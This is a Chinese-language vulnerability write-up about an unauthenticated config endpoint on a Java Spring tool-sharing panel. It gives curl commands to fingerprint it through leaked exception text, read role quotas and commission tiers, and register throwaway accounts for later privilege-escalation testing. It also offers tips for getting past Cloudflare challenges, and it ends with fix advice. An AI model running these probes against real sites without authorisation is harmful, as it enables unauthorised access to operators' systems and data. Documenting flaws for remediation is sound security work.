# Tools Share 面板 GET /api/config/kv 零鉴权读取内部配置（角色配额 / 邀请返佣 / 站点契约）

## 结论

Java Spring 面板子域 `dash.<主域>` 的 `GET /api/config/kv` 没有挂任何鉴权：零 Cookie / 零 Token
即可用 `key=` 参数读出内部枚举型配置。`key` 是枚举白名单（`generator.db.ext.ConfigTypeEnum`），
非法 key 会把 500 异常原文抛回，泄露包名与枚举常量名。

本实例三个可用 key 的返回：

| key | 返回 |
|---|---|
| `RoleLimit` | 200 / 约 2.9KB，数组：每个角色的 `items.api.req` 配额与 `device` 数量（admin / semrush / adspy / bigspy / chat 等 10+ 角色） |
| `Invite` | 200，`{"rates":[{rate,rangeMin,rangeMax}...],"duration":180,"miniWithdraw":100}` |
| `SystemConfig` | 200，`{"expire":1800,"contract":{"url":...,"text":...},"hidMenus":[],"siteName":"..."}` |

同一站还开放无验证码、无邮箱验证的自助注册（`POST /api/account/register?ts=<ms>`），
直接签发普通用户 JWT —— 这是后续"admin 端点是否只校验登录态"垂直越权验证的前置身份，两个面分开记账。

## 前置条件

- 零账号 / 零 Cookie / 零 Token。
- 必须 `curl --noproxy '*'` 直连：本机或平台代理对该族目标会 502 / TLS 异常（假阴性）。
- 带 `-k` 与桌面浏览器 UA（Cloudflare 边缘对无 UA 的裸请求会 challenge）。
- 后端为 Java Spring（包名可从无参请求的异常体直接取得）。

## 指纹（两发，不带任何凭据）

```bash
H=https://dash.<主域>; UA='<桌面 Chrome UA>'

# 无参：异常体直出控制器方法签名 + 包名
curl -sk --noproxy '*' -A "$UA" "$H/api/config/kv"
# {"c":500,"msg":"Parameter specified as non-null is null: method com.seo.mitm.controller.ConfigController.getKey, parameter key"}

# 非法 key：异常体直出枚举类
curl -sk --noproxy '*' -A "$UA" --get --data-urlencode 'key=dbPassword' "$H/api/config/kv"
# {"c":500,"msg":"No enum constant generator.db.ext.ConfigTypeEnum.dbPassword"}
```

看到 `ConfigController.getKey` + `ConfigTypeEnum` 即确认攻击面，且已知 key 为枚举白名单。

## 复现（三发定论）

```bash
# 1) 角色配额表
curl -sk --noproxy '*' -A "$UA" --get --data-urlencode 'key=RoleLimit'    "$H/api/config/kv"

# 2) 邀请返佣阶梯 + 提现门槛
curl -sk --noproxy '*' -A "$UA" --get --data-urlencode 'key=Invite'       "$H/api/config/kv"

# 3) 站点契约配置
curl -sk --noproxy '*' -A "$UA" --get --data-urlencode 'key=SystemConfig' "$H/api/config/kv"
```

判据（全部看 body，不看状态码字面）：

- 命中：HTTP 200 且顶层为 `{"c":0,"data":...}`。
- `RoleLimit`：`data` 是数组，元素形如
  `{"role":"admin","items":{"api":{"req":10000,"check":true,"daily":true}},"device":10}`；
  还能看到 `semrush.cheap` / `semrush.guru` / `adspy.plus` / `bigspy.plus` 等内部套餐分层。
- `Invite`：`data.rates` 四档（0.15 / 0.2 / 0.25 / 0.3，最后一档 `rangeMax=-1` 表示无上限）+ `duration` + `miniWithdraw`。
- `SystemConfig`：`data.siteName` / `data.contract` / `data.expire` / `data.hidMenus`。

## 必做对照：排除"整站鉴权失效"的误判

```bash
for p in /api/account/admin/users /api/invite/admin/withdrawList /api/subscription/admin/all; do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null -w "%{http_code} $p\n" "$H$p"
done
# 期望三行全部 401：{"c":401,"msg":"Token 无效或过期 请重新登录 code 1"}
```

三个管理端点都 401、只有 `/api/config/kv` 200 ⇒ 是单点漏挂鉴权，不是整站鉴权层失效。
没有这一步就下结论，会被"整站本来就没鉴权"这条替代解释推翻。

## 附带面：开放注册（为越权验证准备身份，不是本条结论）

```bash
TS=$(date +%s%3N)
curl -sk --noproxy '*' -A "$UA" -X POST "$H/api/account/register?ts=$TS" \
  -H 'Content-Type: application/json' \
  -d '{"username":"probe_'"$RANDOM"'","password":"<自定口令>","email":"probe_'"$RANDOM"'@example.org"}'
# 200 {"c":0,"data":{"token":"<JWT RS256>","username":"...","roles":["chat.free","user"]}}
```

无验证码、无邮箱验证、无邀请码强制。此步骤只证明"能拿到普通用户身份"，
不等于拿到后台管理权限 —— 后台是否只校验登录态要另立一条验证。

## 影响与定界

泄露的是运营侧的角色/配额/返佣/站点契约配置，本实例未出现数据库口令、签名密钥或第三方支付凭据，
按 low 记。真实价值是两点：① 内部枚举值（RoleLimit/Invite/SystemConfig）可反推产品功能与计费模型；
② 顺带签发的普通用户 JWT 是垂直越权验证的入场券。

## 失败时的常见原因

1. **走了代理**：502 / TLS 异常 → 加 `--noproxy '*'`（本条全程直连）。
2. **不带 UA 或 `-k`**：Cloudflare 边缘直接 challenge，返回 HTML 挑战页而不是 JSON。
3. **只看状态码**：接口把业务错误也包在 HTTP 200 里（`c:500`），必须读 body 的 `c` 字段。
4. **随手猜 key**：`key` 是枚举，猜错只会得到 500；先用无参请求拿到控制器/枚举名，再试 `RoleLimit`/`Invite`/`SystemConfig`。
5. **站点已修补**：该端点补上鉴权后直接 401，差分消失 —— 此时改用同站其他 `/api/*` 端点重新枚举鉴权边界。

## 修复口径

- 在 `ConfigController.getKey` 前加统一鉴权（至少登录态 + 管理员角色），不要依赖前端隐藏入口。
- `key` 用显式白名单，未知 key 返回统一 400，不要把 Java 枚举常量名、包名、方法签名回显给调用方。
- 统一异常包装（不要 `c:500` + 原始异常 message 直出）。